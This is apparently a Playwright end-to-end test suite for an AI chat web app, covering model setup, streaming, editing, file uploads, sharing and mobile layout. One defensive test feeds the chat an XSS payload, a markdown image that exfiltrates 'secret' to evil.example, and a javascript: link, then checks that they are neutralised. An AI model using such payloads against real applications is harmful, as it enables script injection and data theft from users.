import { expect, test, type Page } from '@playwright/test';
import { execFileSync } from 'node:child_process';
import { newEmail, register } from './helpers';

const composer = (page: Page) => page.getByRole('textbox', { name: 'Message', exact: true });
const say = async (page: Page, text: string) => { await composer(page).fill(text); await page.getByRole('button', { name: 'Send', exact: true }).click(); };
const finished = (page: Page) => expect(page.getByRole('button', { name: 'Stop' })).toHaveCount(0, { timeout: 15_000 });

test.describe.configure({ mode: 'serial' });

test('an administrator connects OpenRouter and picks models', async ({ page }) => {
  const email = newEmail('admin');
  await register(page, 'Admin', email);
  await page.goto('/admin/ai');
  await expect(page.getByText('There is no page here')).toBeVisible(); // not an administrator yet
  execFileSync('node', ['packages/database/dist/grant-admin-cli.js', email]);
  await page.goto('/admin/ai');
  await page.getByLabel('OpenRouter key').fill('bad-key');
  await page.getByRole('button', { name: 'Test and save key' }).click();
  await expect(page.getByText('Fill this in.')).toBeVisible();
  await page.getByLabel('OpenRouter key').fill('sk-or-v1-test-key-9876');
  await page.getByRole('button', { name: 'Test and save key' }).click();
  await expect(page.getByText('Key …9876 is saved and encrypted.')).toBeVisible();
  await expect(page.getByLabel('Offer Google: Test Flash', { exact: true })).toBeChecked();
  await page.getByRole('button', { name: 'All', exact: true }).click();
  await page.getByLabel('Offer Acme: Unlisted').check();
  await expect(page.getByLabel('Offer Acme: Unlisted')).toBeChecked();
  await page.getByLabel('Margin added on top (%)').fill('50');
  await expect(page.getByText('uses 15 credits')).toBeVisible();
  await page.getByLabel('Margin added on top (%)').fill('20');
});

test('chat: stream, format, edit, rewrite, switch versions, reload', async ({ page }) => {
  const problems: string[] = [];
  page.on('console', (m) => { if (m.type() === 'error') problems.push(m.text()); });
  page.on('pageerror', (e) => problems.push(e.message));
  await register(page, 'Nila', newEmail('chat'));
  // Without credits, the message must come back, not vanish.
  execFileSync('psql', [process.env.DATABASE_URL!, '-qc', `UPDATE credit_wallets SET plan_balance = 0, balance = 0 WHERE organization_id IN (SELECT organization_id FROM organization_members m JOIN users u ON u.id = m.user_id WHERE u.name = 'Nila')`]);
  await page.getByRole('link', { name: 'AI Chat' }).click();
  await say(page, 'too early');
  await expect(page.getByText('Not enough credits.')).toBeVisible();
  await expect(composer(page)).toHaveValue('too early');
  problems.length = 0;

  execFileSync('psql', [process.env.DATABASE_URL!, '-qc', `UPDATE credit_wallets SET plan_balance = 0, balance = 500000 WHERE organization_id IN (SELECT organization_id FROM organization_members m JOIN users u ON u.id = m.user_id WHERE u.name = 'Nila')`]);
  await say(page, 'வணக்கம் OmniAI');
  await expect(page).toHaveURL(/\/chat\/[\w-]{36}/);
  await finished(page);
  await expect(page.locator('strong', { hasText: 'வணக்கம் OmniAI' })).toBeVisible();
  await expect(page.locator('.hljs-keyword', { hasText: 'const' })).toBeVisible();
  await expect(page.getByText('1.2 credits')).toBeVisible();
  await expect(page.getByRole('navigation', { name: 'Chats' }).getByRole('button', { name: 'வணக்கம் OmniAI', exact: true })).toBeVisible();

  await page.getByRole('button', { name: 'Edit' }).click();
  await page.getByRole('textbox', { name: 'Message' }).first().fill('second try');
  await page.getByRole('button', { name: 'Send edited message' }).click();
  await finished(page);
  await expect(page.getByText('2 of 2')).toBeVisible();
  await page.getByRole('button', { name: 'Previous version' }).click();
  await expect(page.locator('strong', { hasText: 'வணக்கம் OmniAI' })).toBeVisible();
  await page.getByRole('button', { name: 'Write again' }).click();
  await finished(page);
  await expect(page.getByText('2 of 2')).toBeVisible();
  await page.reload();
  await expect(page.locator('strong', { hasText: 'வணக்கம் OmniAI' })).toBeVisible();
  expect(problems).toEqual([]);
});

test('chat: stop, failure, keep going across chats and reloads', async ({ page }) => {
  await signInWithCredits(page, 'Runner');
  // The first message gives the chat its address. Nothing may flicker while that happens.
  await page.evaluate(() => {
    const seen: boolean[] = ((window as unknown as { seen: boolean[] }).seen = []);
    const look = () => { seen.push(!!document.querySelector('button[aria-label="Stop"]')); requestAnimationFrame(look); };
    look();
  });
  await say(page, 'count [slow]');
  await expect(page.getByText('word5')).toBeVisible();
  const seen = await page.evaluate(() => (window as unknown as { seen: boolean[] }).seen);
  expect(seen.slice(seen.indexOf(true)).every(Boolean)).toBe(true);
  await page.getByRole('button', { name: 'Stop' }).click();
  await expect(page.getByText('Stopped. The text so far is kept.')).toBeVisible();

  await say(page, 'now [fail]');
  await expect(page.getByText('You were not charged for this reply.')).toBeVisible();

  await say(page, 'again [slow]');
  await expect(page.getByText('word3')).toBeVisible();
  await page.getByRole('button', { name: 'New chat' }).click();
  await expect(page.getByText('What are you working on?')).toBeVisible();
  await page.getByRole('navigation', { name: 'Chats' }).getByRole('button', { name: 'count [slow]', exact: true }).click();
  await expect(page.getByText('word15')).toBeVisible();
  await page.reload(); // the server keeps writing
  await expect(page.getByText('word30')).toBeVisible({ timeout: 10_000 });
  await page.getByRole('button', { name: 'Stop' }).click();
  await finished(page);
});

test('files, model choice, folders, search, sharing, deleting', async ({ page, browser }) => {
  await signInWithCredits(page, 'Files');
  await page.locator('input[type=file]').setInputFiles([{ name: 'விலை.csv', mimeType: 'text/csv', buffer: Buffer.from('rice,250') }, { name: 'virus.exe', mimeType: 'x', buffer: Buffer.from('MZ') }]);
  await expect(page.getByText('This file type is not supported.')).toBeVisible();
  await expect(page.getByText('விலை.csv')).toBeVisible();
  await page.getByRole('button', { name: /^Model:/ }).click();
  await page.getByLabel('Search models').fill('large');
  await page.keyboard.press('Enter');
  await say(page, 'read the price list');
  await finished(page);
  await expect(page.getByRole('article', { name: 'OpenAI: Test Large' })).toBeVisible();

  await page.getByRole('button', { name: 'New folder' }).click();
  await page.getByLabel('Folder name').fill('Shop');
  await page.getByRole('button', { name: 'Save' }).click();
  await expect(page.getByText('Your chats will be listed here.')).toBeVisible();
  await page.getByRole('button', { name: 'Folder: Shop' }).click();
  await page.getByRole('menuitem', { name: 'All chats' }).click();
  await page.getByRole('button', { name: 'Options for read the price list' }).click();
  await page.getByRole('menuitem', { name: 'Move to Shop' }).click();
  await page.getByRole('button', { name: 'Folder: All chats' }).click();
  await page.getByRole('menuitem', { name: 'Shop' }).click();
  await expect(page.getByRole('navigation', { name: 'Chats' }).getByText('read the price list')).toBeVisible();
  await page.getByRole('searchbox').fill('nothing like this');
  await expect(page.getByText('No chat mentions')).toBeVisible();
  await page.getByRole('searchbox').fill('');

  const download = page.waitForEvent('download');
  await page.getByRole('button', { name: 'Chat options' }).click();
  await page.getByRole('menuitem', { name: 'Download as text (.md)' }).click();
  expect((await download).suggestedFilename()).toBe('read the price list.md');

  await page.getByRole('button', { name: 'Share', exact: true }).click();
  await page.getByLabel('Anyone with the link').check();
  await page.getByRole('button', { name: 'Create link' }).click();
  const url = await page.getByText(/\/share#/).innerText();
  const guest = await (await browser.newContext({ locale: 'en-US' })).newPage();
  await guest.goto(url);
  await expect(guest.getByRole('heading', { name: 'read the price list' })).toBeVisible();
  await page.getByRole('button', { name: 'Stop sharing' }).click();
  await expect(page.getByText('The link no longer works.')).toBeVisible();
  await guest.reload();
  await expect(guest.getByText('This link does not work.')).toBeVisible();
  await page.keyboard.press('Escape');

  await page.getByRole('button', { name: 'Options for read the price list' }).click();
  await page.getByRole('menuitem', { name: 'Delete' }).click();
  await page.getByRole('alertdialog').getByRole('button', { name: 'Delete' }).click();
  await expect(page.getByText('What are you working on?')).toBeVisible();
  await page.goto('/billing');
  await page.getByText('By model').click();
  await expect(page.getByRole('cell', { name: 'openai/test-large' })).toBeVisible();
});

test('a question asked on the overview opens a chat and is answered', async ({ page }) => {
  await signInWithCredits(page, 'Asker');
  await page.goto('/');
  await page.getByLabel('Ask AI anything').fill('from the front page');
  await page.keyboard.press('Enter');
  await expect(page.locator('strong', { hasText: 'from the front page' })).toBeVisible();
  await finished(page);
  await expect(page.getByRole('article')).toHaveCount(2); // sent once
  await page.getByRole('button', { name: 'New chat' }).click();
  await page.getByRole('button', { name: 'Explain cash flow to me with a simple example' }).click();
  await expect(composer(page)).toHaveValue('Explain cash flow to me with a simple example');
});

test('a message sent before the models have loaded is not lost', async ({ page }) => {
  await signInWithCredits(page, 'Quick');
  await page.route('**/api/v1/ai/models', async (route) => { await new Promise((r) => setTimeout(r, 1500)); await route.continue(); });
  await page.goto('/chat', { waitUntil: 'commit' });
  await composer(page).pressSequentially('quick question');
  await composer(page).press('Enter');
  await expect(page.locator('strong', { hasText: 'quick question' })).toBeVisible();
  await finished(page);
  await expect(page.getByRole('article')).toHaveCount(2); // sent once
});

test('untrusted replies cannot run script or load remote images', async ({ page }) => {
  await signInWithCredits(page, 'Safe');
  const outside: string[] = [];
  page.on('request', (r) => { if (!r.url().startsWith('http://localhost') && !/^(data|blob):/.test(r.url())) outside.push(r.url()); });
  await say(page, '<img src=x onerror="window.pwned=1"> ![leak](https://evil.example/?q=secret) [click](javascript:alert(1))');
  await finished(page);
  await expect(page.getByRole('link', { name: 'leak' })).toBeVisible();
  expect(await page.evaluate(() => (window as { pwned?: number }).pwned)).toBeUndefined();
  expect(await page.locator('.prose-chat img').count()).toBe(0);
  expect(await page.locator('.prose-chat a[href^="javascript"]').count()).toBe(0);
  expect(outside).toEqual([]);
});

for (const width of [360, 820, 1280]) {
  test(`chat fits a ${width}px screen in every language`, async ({ page }) => {
    await page.setViewportSize({ width, height: 780 });
    await signInWithCredits(page, `Fit${width}`);
    await say(page, 'ஒரு நீண்ட செய்தி '.repeat(20));
    await finished(page);
    for (const locale of ['en', 'ta', 'si']) {
      await page.context().addCookies([{ name: 'locale', value: locale, url: page.url() }]);
      await page.reload();
      await expect(page.locator('.prose-chat')).toBeVisible();
      const extra = await page.evaluate(() => [document.documentElement.scrollWidth - innerWidth, document.documentElement.scrollHeight - innerHeight]);
      expect(extra[0], locale).toBeLessThanOrEqual(0);
      expect(extra[1], locale).toBeLessThanOrEqual(0); // only the messages scroll, never the page
    }
  });
}

async function signInWithCredits(page: Page, name: string) {
  const email = newEmail(name.toLowerCase());
  await register(page, name, email);
  execFileSync('psql', [process.env.DATABASE_URL!, '-qc', `UPDATE credit_wallets SET plan_balance = 0, balance = 500000 WHERE organization_id IN (SELECT organization_id FROM organization_members m JOIN users u ON u.id = m.user_id WHERE u.email = '${email}')`]);
  await page.goto('/chat');
}

test('nothing on the overview sticks out of a phone screen, in any language', async ({ page }) => {
  await page.setViewportSize({ width: 360, height: 800 });
  await signInWithCredits(page, 'Narrow');
  for (const locale of ['en', 'ta', 'si']) {
    await page.context().addCookies([{ name: 'locale', value: locale, url: page.url() }]);
    await page.goto('/');
    await expect(page.locator('main a[href="/billing"]').first()).toBeVisible();
    const out = await page.locator('main').evaluate((main) =>
      [...main.querySelectorAll('*')].filter((e) => {
        const r = e.getBoundingClientRect();
        return r.width > 1 && r.right > innerWidth - 12;
      }).filter((e) => e.children.length === 0).map((e) => e.textContent));
    expect(out, locale).toEqual([]);
  }
});
